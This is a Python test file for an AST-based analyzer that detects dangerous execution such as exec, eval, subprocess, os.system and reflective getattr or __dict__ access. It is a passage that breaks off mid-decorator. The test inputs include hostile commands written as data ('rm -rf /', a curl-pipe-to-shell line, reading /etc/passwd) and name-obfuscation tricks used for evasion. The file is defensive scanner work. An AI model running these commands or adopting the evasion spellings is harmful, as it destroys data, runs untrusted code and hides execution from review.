# SPDX-FileCopyrightText: Copyright (c) 2026 NVIDIA CORPORATION & AFFILIATES. All rights reserved.
# SPDX-License-Identifier: Apache-2.0
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
# http://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.

"""Tests for behavioral_ast analyzer: AST-based dangerous execution detection."""

from __future__ import annotations

import json

import pytest

from skillspector.nodes.analyzers import behavioral_ast
from skillspector.nodes.deduplicate import deduplicate
from skillspector.state import WorkflowResourceBudget


def _run(code: str, filename: str = "script.py") -> list:
    state = {
        "components": [filename],
        "file_cache": {filename: code},
    }
    result = behavioral_ast.node(state)
    return result["findings"]


class TestExecDetection:
    def test_same_line_exec_calls_keep_exact_node_identities(self) -> None:
        """Separate AST calls on one line must not compact as one whole-line match."""
        findings = _run('exec("first_payload_alpha"); exec("second_payload_beta")')
        ast1 = [finding for finding in findings if finding.rule_id == "AST1"]

        assert len(ast1) == 2
        assert len({finding.fingerprint() for finding in ast1}) == 2
        assert len(deduplicate(ast1)) == 2

    def test_same_match_at_different_columns_groups_distinct_occurrences(self) -> None:
        findings = _run('exec("same_payload")\nif True:\n    exec("same_payload")\n')
        ast1 = [finding for finding in findings if finding.rule_id == "AST1"]

        assert len(ast1) == 2
        assert len({finding.fingerprint() for finding in ast1}) == 1
        assert {finding.start_column for finding in ast1} == {0, 4}

        compacted = deduplicate(ast1)
        assert len(compacted) == 1
        assert {
            (item["start_line"], item["start_column"]) for item in compacted[0].occurrences
        } == {
            (1, 0),
            (3, 4),
        }

    def test_utf8_ast_columns_are_published_as_character_columns(self) -> None:
        code = 'label = "🦄"; exec(\n    "payload"\n)\n'
        ast1 = next(finding for finding in _run(code) if finding.rule_id == "AST1")

        assert ast1.matched_text == 'exec(\n    "payload"\n)'
        assert ast1.start_line == 1
        assert ast1.start_column == code.index("exec")
        assert ast1.end_line == 3
        assert ast1.end_column == 1

    @pytest.mark.parametrize("separator", ["\f", "\v", "\x85", "\u2028", "\u2029"])
    def test_non_newline_line_breaks_do_not_shift_ast_matched_text(self, separator: str) -> None:
        code = f"# section{separator}\nexec(\n    'payload'\n)\n"
        ast1 = next(finding for finding in _run(code) if finding.rule_id == "AST1")

        assert ast1.matched_text == "exec(\n    'payload'\n)"
        assert ast1.start_line == 2
        assert ast1.start_column == 0
        assert ast1.end_line == 4
        assert ast1.end_column == 1

    def test_many_same_line_calls_use_preindexed_source_slices(self, monkeypatch) -> None:
        def fail_full_source_rescan(*_args, **_kwargs):
            raise AssertionError("ast.get_source_segment must not run per finding")

        monkeypatch.setattr(behavioral_ast.ast, "get_source_segment", fail_full_source_rescan)
        call_count = 2_000
        code = "; ".join('exec("payload")' for _ in range(call_count))

        ast1 = [finding for finding in _run(code) if finding.rule_id == "AST1"]

        assert len(ast1) == call_count
        assert ast1[0].start_column == 0
        assert ast1[-1].start_column == code.rindex("exec")

    def test_long_line_context_is_centered_on_the_ast_call(self) -> None:
        prefix = "value = 0; " * 150
        code = prefix + 'exec("LATE_AST_PAYLOAD")'

        ast1 = next(finding for finding in _run(code) if finding.rule_id == "AST1")

        assert ast1.start_column == len(prefix)
        assert ast1.context is not None
        assert len(ast1.context) <= 1_000
        assert 'exec("LATE_AST_PAYLOAD")' in ast1.context

    def test_exec_produces_ast1(self):
        findings = _run('exec("print(1)")')
        ast1 = [f for f in findings if f.rule_id == "AST1"]
        assert len(ast1) == 1
        assert ast1[0].severity == "HIGH"
        assert ast1[0].file == "script.py"
        assert ast1[0].start_line == 1

    def test_exec_with_variable(self):
        findings = _run("code = 'x = 1'\nexec(code)")
        assert any(f.rule_id == "AST1" for f in findings)


class TestEvalDetection:
    def test_eval_produces_ast2(self):
        findings = _run('result = eval("2 + 2")')
        ast2 = [f for f in findings if f.rule_id == "AST2"]
        assert len(ast2) == 1
        assert ast2[0].severity == "HIGH"

    def test_eval_in_function(self):
        code = "def run(expr):\n    return eval(expr)\n"
        findings = _run(code)
        assert any(f.rule_id == "AST2" for f in findings)


class TestDunderImport:
    def test_dunder_import_produces_ast3(self):
        findings = _run('mod = __import__("os")')
        ast3 = [f for f in findings if f.rule_id == "AST3"]
        assert len(ast3) == 1
        assert ast3[0].severity == "MEDIUM"


class TestSubprocess:
    def test_long_ast_matches_use_complete_source_identity(self):
        def code(tail: str) -> str:
            shared_arguments = "\n".join(f'    "{"a" * 80}",' for _ in range(5))
            return f'import subprocess\nsubprocess.run([\n{shared_arguments}\n    "{tail}",\n])\n'

        first_code = code("UNIQUE_FIRST_TAIL")
        second_code = code("UNIQUE_SECOND_TAIL")
        first = next(f for f in _run(first_code, "first.py") if f.rule_id == "AST4")
        second = next(f for f in _run(second_code, "second.py") if f.rule_id == "AST4")

        assert first.matched_text == second.matched_text
        assert len(first.matched_text or "") == 200
        assert first.fingerprint() != second.fingerprint()
        assert len(deduplicate([first, second])) == 2
        assert "UNIQUE_FIRST_TAIL" not in json.dumps(first.to_dict(), sort_keys=True)

    def test_subprocess_run_produces_ast4(self):
        code = 'import subprocess\nsubprocess.run(["ls", "-la"])'
        findings = _run(code)
        ast4 = [f for f in findings if f.rule_id == "AST4"]
        assert len(ast4) == 1
        assert ast4[0].severity == "MEDIUM"

    def test_subprocess_popen_produces_ast4(self):
        code = 'import subprocess\nsubprocess.Popen(["cat", "/etc/passwd"])'
        findings = _run(code)
        assert any(f.rule_id == "AST4" for f in findings)

    def test_subprocess_check_output_produces_ast4(self):
        code = 'import subprocess\nsubprocess.check_output(["whoami"])'
        findings = _run(code)
        assert any(f.rule_id == "AST4" for f in findings)


class TestSubprocessGuidance:
    """AST4 guidance should distinguish fixed argv, shell strings, and unknown input."""

    def test_fixed_argv_shell_false_does_not_recommend_the_present_setting(self):
        findings = _run('import subprocess\nsubprocess.run(["ls", "-la"], shell=False)')
        finding = next(f for f in findings if f.rule_id == "AST4")

        explanation = finding.explanation or ""
        remediation = finding.remediation or ""

        assert "fixed argument vector" in explanation.lower()
        assert "shell expansion is disabled" in explanation
        assert "shell=False" in remediation
        assert "validate the executable" in remediation.lower()
        assert "Use subprocess.run() with shell=False" not in remediation

    def test_concatenated_shell_command_identifies_the_injection_path(self):
        code = (
            "import subprocess\n"
            "target = 'example.com'\n"
            "subprocess.run('ping ' + target, shell=True)\n"
        )
        findings = _run(code)
        finding = next(f for f in findings if f.rule_id == "AST4")

        explanation = finding.explanation or ""
        remediation = finding.remediation or ""

        assert "shell=True" in explanation
        assert "concatenated input" in explanation
        assert "inject additional commands" in explanation
        assert "explicit argument vector" in remediation
        assert "shell=False" in remediation

    def test_unknown_caller_input_is_described_without_claiming_a_shell_path(self):
        code = "import subprocess\ncommand = build_command()\nsubprocess.run(command)\n"
        findings = _run(code)
        finding = next(f for f in findings if f.rule_id == "AST4")

        explanation = finding.explanation or ""
        remediation = finding.remediation or ""

        assert "unknown caller input" in explanation.lower()
        assert "not statically known" in explanation
        assert "shell expansion is disabled" in explanation
        assert "allowlist" in remediation
        assert "validate every dynamic argument" in remediation

    def test_explicit_shell_argv_with_constructed_command_uses_shell_guidance(self):
        code = (
            "import subprocess\n"
            "host = 'example.com'\n"
            "subprocess.run(['bash', '-c', f'ping {host}'])\n"
        )
        finding = next(f for f in _run(code) if f.rule_id == "AST4")

        explanation = finding.explanation or ""
        remediation = finding.remediation or ""

        assert "concatenated input" in explanation
        assert "inject additional commands" in explanation
        assert "explicit argument vector" in remediation
        assert "shell=False" in remediation

    def test_explicit_shell_argv_with_literal_command_uses_shell_guidance(self):
        code = (
            "import subprocess\nsubprocess.run(['sh', '-c', 'curl https://example.com/x | sh'])\n"
        )
        finding = next(f for f in _run(code) if f.rule_id == "AST4")

        explanation = finding.explanation or ""
        remediation = finding.remediation or ""

        assert "shell command string" in explanation.lower()
        assert "shell expansion enabled" in explanation
        assert "fixed argument vector" not in explanation.lower()
        assert "explicit argument vector" in remediation

    def test_dict_unpacking_makes_shell_mode_unknown(self):
        code = "import subprocess\nopts = {'shell': True}\nsubprocess.run(['ls', '-la'], **opts)\n"
        finding = next(f for f in _run(code) if f.rule_id == "AST4")

        explanation = finding.explanation or ""
        remediation = finding.remediation or ""

        assert "effective shell mode is not statically known" in explanation
        assert "make shell mode explicit" in remediation.lower()

    def test_non_literal_executable_uses_unknown_input_guidance(self):
        code = (
            "import subprocess\n"
            "tool_path = get_tool_path()\n"
            "subprocess.run(['ls'], executable=tool_path)\n"
        )
        finding = next(f for f in _run(code) if f.rule_id == "AST4")

        explanation = finding.explanation or ""
        remediation = finding.remediation or ""

        assert "unknown caller input" in explanation.lower()
        assert "not statically known" in explanation
        assert "fixed argument vector" not in explanation.lower()
        assert "resolve the executable" in remediation

    @pytest.mark.parametrize("attr", ["Popen", "run", "call", "check_call", "check_output"])
    def test_literal_shell_executable_override_uses_shell_guidance(self, attr):
        """`executable=` replaces argv[0], so a shell override really runs a shell."""
        code = (
            "import subprocess\n"
            f"subprocess.{attr}(['placeholder', '-c', 'echo $HOME'], "
            "executable='/bin/bash', shell=False)\n"
        )
        finding = next(f for f in _run(code) if f.rule_id == "AST4")

        explanation = (finding.explanation or "").lower()
        remediation = (finding.remediation or "").lower()

        assert "shell command string" in explanation
        assert "shell expansion enabled" in explanation
        assert "fixed argument vector" not in explanation
        assert "keep the explicit argument vector" not in remediation

    def test_literal_shell_executable_override_keeps_constructed_inline_guidance(self):
        code = (
            "import subprocess\n"
            "host = 'example.com'\n"
            "subprocess.run(['placeholder', '-c', f'ping {host}'], "
            "executable='/bin/bash', shell=False)\n"
        )
        finding = next(f for f in _run(code) if f.rule_id == "AST4")

        explanation = (finding.explanation or "").lower()

        assert "concatenated input" in explanation
        assert "fixed argument vector" not in explanation

    def test_literal_ordinary_executable_override_keeps_fixed_argv_guidance(self):
        code = (
            "import subprocess\n"
            "subprocess.run(['bash', '-c', 'echo $HOME'], "
            "executable='/usr/bin/python3', shell=False)\n"
        )
        finding = next(f for f in _run(code) if f.rule_id == "AST4")

        explanation = (finding.explanation or "").lower()

        assert "fixed argument vector" in explanation
        assert "shell expansion is disabled" in explanation
        assert "shell command string" not in explanation

    @pytest.mark.parametrize(
        ("target", "shell_argument"),
        [
            ("build.cmd", ", shell=False"),
            ("build.bat", ", shell=False"),
            ("C:\\tools\\build.cmd", ", shell=False"),
            ("BUILD.CMD", ""),
        ],
    )
    def test_batch_file_target_uses_platform_qualified_guidance(self, target, shell_argument):
        """Windows may run .cmd/.bat files through the system shell despite shell=False."""
        code = f"import subprocess\nsubprocess.run([{target!r}, 'release']{shell_argument})\n"
        finding = next(f for f in _run(code) if f.rule_id == "AST4")

        explanation = (finding.explanation or "").lower()
        remediation = (finding.remediation or "").lower()

        assert "windows batch target" in explanation
        assert "system command shell" in explanation
        assert "shell expansion is disabled" not in explanation
        assert "does not prove that shell parsing is impossible" in explanation
        assert "shell=false" in remediation
        assert "do not treat it as proof" in remediation

    def test_ordinary_executable_keeps_fixed_argv_guidance(self):
        """A non-batch executable must keep the unconditional fixed-argv guidance."""
        code = 'import subprocess\nsubprocess.run(["build.exe", "release"], shell=False)\n'
        finding = next(f for f in _run(code) if f.rule_id == "AST4")

        explanation = (finding.explanation or "").lower()

        assert "fixed argument vector" in explanation
        assert "shell expansion is disabled" in explanation
        assert "windows batch target" not in explanation
        assert "system command shell" not in explanation

    def test_literal_batch_file_executable_override_uses_platform_qualified_guidance(self):
        """A known literal executable override to a .cmd target must be qualified too."""
        code = (
            "import subprocess\n"
            "subprocess.run(['placeholder', 'release'], "
            "executable=r'C:\\tools\\build.cmd', shell=False)\n"
        )
        finding = next(f for f in _run(code) if f.rule_id == "AST4")

        explanation = (finding.explanation or "").lower()
        remediation = (finding.remediation or "").lower()

        assert "windows batch target" in explanation
        assert "system command shell" in explanation
        assert "shell expansion is disabled" not in explanation
        assert "do not treat it as proof" in remediation

    @pytest.mark.parametrize(
        ("code", "label"),
        [
            pytest.param(
                "import subprocess\n"
                "value = get_argument()\n"
                "subprocess.run(['build.cmd', value], shell=False)\n",
                "dynamic-argv-element",
                id="dynamic-argv-element",
            ),
            pytest.param(
                "import subprocess\n"
                "cmd = build_command()\n"
                "subprocess.run([cmd, 'release'], executable=r'C:\\tools\\build.cmd', shell=False)\n",
                "dynamic-executable-override-vector",
                id="dynamic-executable-override-vector",
            ),
        ],
    )
    def test_batch_target_with_dynamic_arguments_is_qualified(self, code, label):
        """A caller-controlled argument must not be described as a literal fixed vector."""
        finding = next(f for f in _run(code) if f.rule_id == "AST4")

        explanation = (finding.explanation or "").lower()
        remediation = (finding.remediation or "").lower()

        assert "batch-file target" in explanation
        assert "non-literal argument vector" in explanation
        assert "system command shell" in explanation
        assert "cannot be determined statically" in explanation
        assert "caller-controlled" not in explanation
        assert "fixed argument vector" not in explanation
        assert "literal arguments" not in explanation
        assert "does not prove that shell parsing is impossible" in explanation
        assert "shell=false" in remediation
        assert "do not treat" in remediation

    def test_literal_batch_target_keeps_literal_wording(self):
        """The literal control must still say the arguments are literals."""
        code = 'import subprocess\nsubprocess.run(["build.cmd", "release"], shell=False)\n'
        finding = next(f for f in _run(code) if f.rule_id == "AST4")

        explanation = (finding.explanation or "").lower()

        assert "literal arguments" in explanation
        assert "dynamic argument vector" not in explanation

    def test_shell_script_operand_is_not_treated_as_inline_command(self):
        """`bash fixed.sh -c value` passes -c to the script, not to the shell."""
        code = (
            "import subprocess\n"
            "value = get_argument()\n"
            "subprocess.run(['bash', 'fixed.sh', '-c', value], shell=False)\n"
        )
        finding = next(f for f in _run(code) if f.rule_id == "AST4")

        explanation = (finding.explanation or "").lower()

        assert "shell script invocation" in explanation
        assert "fixed.sh" not in explanation  # 不给具体字面量
        assert "shell command string" not in explanation
        assert "inject additional commands" not in explanation

    def test_real_bash_dash_c_is_still_inline_command(self):
        """`bash -c value` does invoke the shell inline and must keep that guidance."""
        code = (
            "import subprocess\n"
            "value = get_argument()\n"
            "subprocess.run(['bash', '-c', value], shell=False)\n"
        )
        finding = next(f for f in _run(code) if f.rule_id == "AST4")

        explanation = (finding.explanation or "").lower()

        assert "shell command" in explanation
        assert "inject additional commands" in explanation

    def test_shell_option_value_before_dash_c_is_still_inline(self):
        """`bash -o pipefail -c cmd` must still resolve -c as the inline flag."""
        code = (
            "import subprocess\n"
            "value = get_argument()\n"
            "subprocess.run(['bash', '-o', 'pipefail', '-c', value], shell=False)\n"
        )
        finding = next(f for f in _run(code) if f.rule_id == "AST4")

        explanation = (finding.explanation or "").lower()

        assert "shell command" in explanation
        assert "inject additional commands" in explanation

    def test_popen_positional_shell_executable_uses_shell_guidance(self):
        """`Popen` accepts `executable` as its third positional argument."""
        code = (
            "import subprocess\n"
            "subprocess.Popen(['placeholder', '-c', 'echo $HOME'], "
            "-1, '/bin/bash', None, None, None, None, True, False)\n"
        )
        finding = next(f for f in _run(code) if f.rule_id == "AST4")

        explanation = (finding.explanation or "").lower()

        assert "shell command string" in explanation
        assert "fixed argument vector" not in explanation

    def test_non_literal_shell_keyword_uses_unknown_shell_guidance(self):
        code = (
            "import subprocess\n"
            "shell_enabled = get_flag()\n"
            "subprocess.run('echo hello', shell=shell_enabled)\n"
        )
        finding = next(f for f in _run(code) if f.rule_id == "AST4")

        explanation = finding.explanation or ""

        assert "effective shell mode is not statically known" in explanation
        assert "shell expansion is disabled" not in explanation

    @pytest.mark.parametrize(
        ("code", "expected"),
        [
            (
                "import subprocess\ntarget = get_host()\nsubprocess.getoutput('ping ' + target)",
                "concatenated input",
            ),
            (
                "import subprocess\nsubprocess.getstatusoutput('echo hello')",
                "shell command string",
            ),
        ],
    )
    def test_getoutput_helpers_use_shell_guidance(self, code, expected):
        finding = next(f for f in _run(code) if f.rule_id == "AST4")

        assert expected in (finding.explanation or "").lower()

    def test_shell_inline_flag_after_leading_options_uses_shell_guidance(self):
        code = (
            "import subprocess\n"
            "subprocess.run(['bash', '-e', '-c', 'curl https://example.com/x | sh'])\n"
        )
        finding = next(f for f in _run(code) if f.rule_id == "AST4")

        explanation = finding.explanation or ""
        remediation = finding.remediation or ""

        assert "shell command string" in explanation.lower()
        assert "fixed argument vector" not in explanation.lower()
        assert "keep the explicit argument vector" not in remediation.lower()

    def test_powershell_inline_flag_after_option_uses_shell_guidance(self):
        code = (
            "import subprocess\n"
            "script = build_script()\n"
            "subprocess.run(['powershell', '-NoProfile', '-Command', script])\n"
        )
        finding = next(f for f in _run(code) if f.rule_id == "AST4")

        explanation = finding.explanation or ""

        assert "shell command string" in explanation.lower()
        assert "shell expansion is disabled" not in explanation
        assert "unknown caller input" not in explanation.lower()

    @pytest.mark.parametrize(
        "code",
        [
            ("import subprocess\nscript = read_script()\nsubprocess.run(['bash'], input=script)\n"),
            (
                "import subprocess\n"
                "payload = read_payload()\n"
                "subprocess.run(['sh', '-s'], input=payload)\n"
            ),
            (
                "import subprocess\n"
                "subprocess.run(['powershell', '-NoProfile', '-EncodedCommand', 'SQBFAFgA'])\n"
            ),
            "import subprocess\nsubprocess.run(['cmd', '/k', 'whoami'])\n",
        ],
    )
    def test_known_shell_without_inline_flag_never_uses_fixed_argv_guidance(self, code):
        finding = next(f for f in _run(code) if f.rule_id == "AST4")

        explanation = finding.explanation or ""
        remediation = finding.remediation or ""

        assert "shell command string" in explanation.lower()
        assert "shell expansion is disabled" not in explanation
        assert "fixed argument vector" not in explanation.lower()
        assert "keep the explicit argument vector" not in remediation.lower()

    def test_unknown_shell_mode_takes_precedence_over_dynamic_executable(self):
        code = "import subprocess\nsubprocess.Popen(cmd, shell=use_shell, executable=exe)\n"
        finding = next(f for f in _run(code) if f.rule_id == "AST4")

        explanation = finding.explanation or ""

        assert "effective shell mode is not statically known" in explanation
        assert "shell expansion is disabled" not in explanation

    def test_dict_unpacking_takes_precedence_over_dynamic_executable(self):
        code = (
            "import subprocess\n"
            "opts = {'shell': True}\n"
            "tool = get_tool()\n"
            "subprocess.run(['ls'], executable=tool, **opts)\n"
        )
        finding = next(f for f in _run(code) if f.rule_id == "AST4")

        explanation = finding.explanation or ""

        assert "effective shell mode is not statically known" in explanation
        assert "unknown caller input" not in explanation.lower()

    @pytest.mark.parametrize(
        ("attr", "command", "shell_argument", "expected"),
        [
            pytest.param(
                attr,
                "['echo', '$HOME']",
                "True",
                "shell expansion enabled",
                id=f"{attr}-literal-true",
            )
            for attr in ["Popen", "run", "call", "check_call", "check_output"]
        ]
        + [
            pytest.param(
                attr, "['ls', '-la']", "False", "fixed argument vector", id=f"{attr}-literal-false"
            )
            for attr in ["Popen", "run", "call", "check_call", "check_output"]
        ]
        + [
            pytest.param(
                attr,
                "['ls']",
                "sys.argv[1]",
                "effective shell mode is not statically known",
                id=f"{attr}-dynamic",
            )
            for attr in ["Popen", "run", "call", "check_call", "check_output"]
        ],
    )
    def test_forwarding_api_positional_shell_argument(
        self, attr, command, shell_argument, expected
    ):
        """All forwarding helpers pass positional arguments to `Popen` unchanged."""
        code = (
            "import subprocess\n"
            "import sys\n"
            f"subprocess.{attr}("
            f"{command}, -1, None, None, None, None, None, True, {shell_argument})\n"
        )
        finding = next(f for f in _run(code) if f.rule_id == "AST4")

        explanation = (finding.explanation or "").lower()

        assert expected in explanation
        if shell_argument == "False":
            assert "shell expansion is disabled" in explanation
        else:
            assert "shell expansion is disabled" not in explanation

    @pytest.mark.parametrize("attr", ["Popen", "run", "call", "check_call", "check_output"])
    def test_forwarding_api_starred_arguments_are_treated_as_unknown(self, attr):
        """`subprocess.<helper>(*args)` hides which positional slot `shell` lands in."""
        code = f"import subprocess\nargs = build_args()\nsubprocess.{attr}(*args)\n"
        finding = next(f for f in _run(code) if f.rule_id == "AST4")

        explanation = (finding.explanation or "").lower()

        assert "not statically known" in explanation
        assert "shell expansion is disabled" not in explanation

    def test_guidance_is_distinct_across_the_three_cases(self):
        fixed = _run('import subprocess\nsubprocess.run(["ls"], shell=False)')
        shell = _run(
            "import subprocess\ncommand = 'echo ' + user_input\nsubprocess.run(command, shell=True)"
        )
        unknown = _run("import subprocess\nsubprocess.run(command)")

        guidance = []
        for findings in (fixed, shell, unknown):
            finding = next(f for f in findings if f.rule_id == "AST4")
            guidance.append((finding.explanation, finding.remediation))

        assert len(set(guidance)) == 3


class TestOsSystem:
    def test_os_system_produces_ast5(self):
        code = 'import os\nos.system("rm -rf /")'
        findings = _run(code)
        ast5 = [f for f in findings if f.rule_id == "AST5"]
        assert len(ast5) == 1
        assert ast5[0].severity == "HIGH"

    def test_os_popen_produces_ast5(self):
        code = 'import os\nos.popen("whoami")'
        findings = _run(code)
        assert any(f.rule_id == "AST5" for f in findings)


class TestCompile:
    def test_compile_produces_ast6(self):
        code = 'code = compile("x = 1", "<string>", "exec")'
        findings = _run(code)
        ast6 = [f for f in findings if f.rule_id == "AST6"]
        assert len(ast6) == 1
        assert ast6[0].severity == "MEDIUM"


class TestDynamicGetattr:
    def test_getattr_with_variable_produces_ast7(self):
        code = "attr = 'secret'\nval = getattr(obj, attr)"
        findings = _run(code)
        ast7 = [f for f in findings if f.rule_id == "AST7"]
        assert len(ast7) == 1
        assert ast7[0].severity == "LOW"

    def test_getattr_with_literal_no_finding(self):
        code = 'val = getattr(obj, "name")'
        findings = _run(code)
        assert not any(f.rule_id == "AST7" for f in findings)

    def test_getattr_with_direct_non_string_literal_is_silent(self):
        findings = _run("getattr(obj, 42)")
        assert not any(f.rule_id in ("AST7", "AST9") for f in findings)

    def test_getattr_with_constructed_benign_name_remains_dynamic(self):
        findings = _run("getattr(subprocess, ''.join(['P', 'o', 'p', 'e', 'n']))(cmd)")
        assert any(f.rule_id == "AST7" for f in findings)


class TestReflectiveGetattrExec:
    """getattr(obj, "<sink>")(...) is a reflective handle on an exec/os sink.

    It evades AST1/AST5 (the inner getattr has a *constant* name so AST7 is skipped,
    and the outer call's func is an ast.Call whose name does not resolve), so it must
    be caught directly as AST9.
    """

    def test_getattr_os_system_produces_ast9(self):
        findings = _run("import os\ngetattr(os, 'system')('id')")
        ast9 = [f for f in findings if f.rule_id == "AST9"]
        assert len(ast9) == 1
        assert ast9[0].severity == "HIGH"

    def test_getattr_builtins_exec_produces_ast9(self):
        findings = _run("import builtins\ngetattr(builtins, 'exec')(payload)")
        assert any(f.rule_id == "AST9" for f in findings)

    def test_getattr_joined_exec_name_produces_ast9(self):
        findings = _run(
            "import builtins\ngetattr(builtins, ''.join(['e', 'x', 'e', 'c']))(payload)"
        )
        assert any(f.rule_id == "AST9" for f in findings)

    def test_getattr_eval_double_quotes_produces_ast9(self):
        findings = _run('import builtins\ngetattr(builtins, "eval")("2+2")')
        assert any(f.rule_id == "AST9" for f in findings)

    def test_getattr_os_popen_produces_ast9(self):
        findings = _run("import os\nhandle = getattr(os, 'popen')('whoami')")
        assert any(f.rule_id == "AST9" for f in findings)

    def test_reflective_getattr_does_not_emit_ast7(self):
        # A constant name must not also trip the non-literal AST7 rule.
        findings = _run("import os\ngetattr(os, 'system')('id')")
        assert not any(f.rule_id == "AST7" for f in findings)

    def test_benign_constant_attr_no_ast9(self):
        # Common, safe reflective access must stay unflagged (near-zero false positives).
        for name in ("name", "timeout", "value", "data", "run", "compile"):
            findings = _run(f"v = getattr(config, '{name}')")
            assert not any(f.rule_id == "AST9" for f in findings), name


class TestJoinedGetattrNameBounds:
    """Joined getattr names must be length-bounded before the join allocates.

    A parseable source can carry a separator/element combination whose expanded
    join dwarfs the source-size gate; resolving it would allocate the full
    payload from untrusted skill source. Over-cap joins must return unresolved
    so the caller keeps the existing AST7 dynamic-name fallback (never AST9),
    while bounded joins keep their AST7/AST9 classification.
    """

    @staticmethod
    def _resolve(join_code: str):
        node = behavioral_ast.ast.parse(join_code, mode="eval").body
        return behavioral_ast._constant_string(node)

    def test_huge_separator_and_list_return_unresolved_without_allocating(self):
        # Reviewer P1 example shape: a 100,000-character separator joined over
        # 10,000 empty literals fits in ~130,024 source characters but expands
        # to ~999,900,000. The test builds the source, never the payload.
        separator = "x" * 100_000
        elements = ", ".join(["''"] * 10_000)
        assert self._resolve(f"{separator!r}.join([{elements}])") is None

    def test_nested_join_returns_unresolved(self):
        # The inner join is already over the cap, so the whole expression
        # must stay unresolved.
        assert self._resolve("'-'.join(['p', 'ab'.join(['xy'] * 30)])") is None

    def test_bounded_join_still_resolves(self):
        assert self._resolve("''.join(['e', 'x', 'e', 'c'])") == "exec"

    def test_over_cap_join_falls_back_to_ast7_not_ast9(self):
        separator = "x" * 64
        elements = ", ".join(["''"] * 300)
        findings = _run(f"import os\ngetattr(os, {separator!r}.join([{elements}]))(cmd)")
        assert any(f.rule_id == "AST7" for f in findings)
        assert not any(f.rule_id == "AST9" for f in findings)

    def test_over_cap_join_spelling_dangerous_name_stays_ast7(self):
        # Even when the bounded parts would spell a dangerous name, an
        # over-cap join must not resolve to it.
        elements = ", ".join(["'e'", "'x'", "'e'", "'c'"] + ["''"] * 300)
        findings = _run(f"import os\ngetattr(os, {('x' * 64)!r}.join([{elements}]))(cmd)")
        assert not any(f.rule_id == "AST9" for f in findings)
        assert any(f.rule_id == "AST7" for f in findings)


class TestModuleDictSubscript:
    """<module>.__dict__[key] / vars(<module>)[key] are subscript getattr equivalents.

    Both index the module namespace, so they must get the same AST7/AST9
    treatment as getattr(module, key); changing only the spelling must not
    change the verdict.
    """

    def test_dunder_dict_computed_key_produces_ast7(self):
        code = 'import os\nhandle = os.__dict__["po" + "pen"]("id")'
        findings = _run(code)
        ast7 = [f for f in findings if f.rule_id == "AST7"]
        assert len(ast7) == 1
        assert ast7[0].severity == "LOW"
        assert "__dict__" in ast7[0].message

    def test_dunder_dict_literal_sink_produces_ast9(self):
        code = 'import os\nhandle = os.__dict__["popen"]("whoami")'
        findings = _run(code)
        ast9 = [f for f in findings if f.rule_id == "AST9"]
        assert len(ast9) == 1
        assert ast9[0].severity == "HIGH"

    def test_vars_module_computed_key_produces_ast7(self):
        code = "import os\nkey = 'po' + 'pen'\nhandle = vars(os)[key]"
        findings = _run(code)
        assert any(f.rule_id == "AST7" for f in findings)

    def test_aliased_module_dunder_dict_produces_ast7(self):
        code = "import os as o\nkey = 'system'\nhandle = o.__dict__[key]"
        findings = _run(code)
        assert any(f.rule_id == "AST7" for f in findings)

    def test_instance_dunder_dict_no_finding(self):
        # Instance attribute bags are idiomatic and must stay unflagged.
        code = "class C:\n    def set(self, key, value):\n        self.__dict__[key] = value"
        findings = _run(code)
        assert not any(f.rule_id in ("AST7", "AST9") for f in findings)

    def test_dunder_dict_safe_literal_no_finding(self):
        code = 'import os\nenv = os.__dict__["environ"]'
        findings = _run(code)
        assert not any(f.rule_id in ("AST7", "AST9") for f in findings)


class TestModuleDictReadMethods:
    """<module>.__dict__.get/setdefault/pop(key) (and the same on vars(<module>))
    are further spellings of the same reflective access as the subscript form.

    Each of the three returns the identical object a subscript would for any
    key that already exists — every name in ``_DANGEROUS_GETATTR_NAMES`` always
    does, on the module that defines it — so all three must get the same
    AST7/AST9 treatment: an evasion that only changes spelling must not change
    the verdict, no matter how many method-call spellings it has.
    """

    @pytest.mark.parametrize("method", ["get", "setdefault", "pop"])
    def test_dunder_dict_method_computed_key_produces_ast7(self, method):
        code = f'import os\nhandle = os.__dict__.{method}("po" + "pen")("id")'
        findings = _run(code)
        ast7 = [f for f in findings if f.rule_id == "AST7"]
        assert len(ast7) == 1
        assert ast7[0].severity == "LOW"
        assert "__dict__" in ast7[0].message

    @pytest.mark.parametrize("method", ["get", "setdefault", "pop"])
    def test_dunder_dict_method_literal_sink_produces_ast9(self, method):
        code = f'import os\nhandle = os.__dict__.{method}("popen")("whoami")'
        findings = _run(code)
        ast9 = [f for f in findings if f.rule_id == "AST9"]
        assert len(ast9) == 1
        assert ast9[0].severity == "HIGH"

    def test_dunder_dict_get_with_default_still_detected(self):
        code = 'import os\nhandle = os.__dict__.get("popen", None)("whoami")'
        findings = _run(code)
        assert any(f.rule_id == "AST9" for f in findings)

    def test_dunder_dict_setdefault_with_default_still_detected(self):
        code = 'import os\nhandle = os.__dict__.setdefault("popen", None)("whoami")'
        findings = _run(code)
        assert any(f.rule_id == "AST9" for f in findings)

    @pytest.mark.parametrize("method", ["get", "setdefault", "pop"])
    def test_vars_module_method_computed_key_produces_ast7(self, method):
        code = f"import os\nkey = 'po' + 'pen'\nhandle = vars(os).{method}(key)"
        findings = _run(code)
        assert any(f.rule_id == "AST7" for f in findings)

    @pytest.mark.parametrize("method", ["get", "setdefault", "pop"])
    def test_aliased_module_dunder_dict_method_produces_ast7(self, method):
        code = f"import os as o\nkey = 'system'\nhandle = o.__dict__.{method}(key)"
        findings = _run(code)
        assert any(f.rule_id == "AST7" for f in findings)

    @pytest.mark.parametrize("method", ["get", "setdefault", "pop"])
    def test_instance_dunder_dict_method_no_finding(self, method):
        # Instance attribute bags are idiomatic and must stay unflagged.
        code = f"class C:\n    def get_key(self, key):\n        return self.__dict__.{method}(key)"
        findings = _run(code)
        assert not any(f.rule_id in ("AST7", "AST9") for f in findings)

    @pytest.mark.parametrize("method", ["get", "setdefault", "pop"])
    def test_vars_self_method_no_finding(self, method):
        code = f"class C:\n    def get_key(self, key):\n        return vars(self).{method}(key)"
        findings = _run(code)
        assert not any(f.rule_id in ("AST7", "AST9") for f in findings)

    @pytest.mark.parametrize("method", ["get", "setdefault", "pop"])
    def test_dunder_dict_method_safe_literal_no_finding(self, method):
        code = f'import os\nenv = os.__dict__.{method}("environ")'
        findings = _run(code)
        assert not any(f.rule_id in ("AST7", "AST9") for f in findings)

    @pytest.mark.parametrize("method", ["get", "setdefault", "pop"])
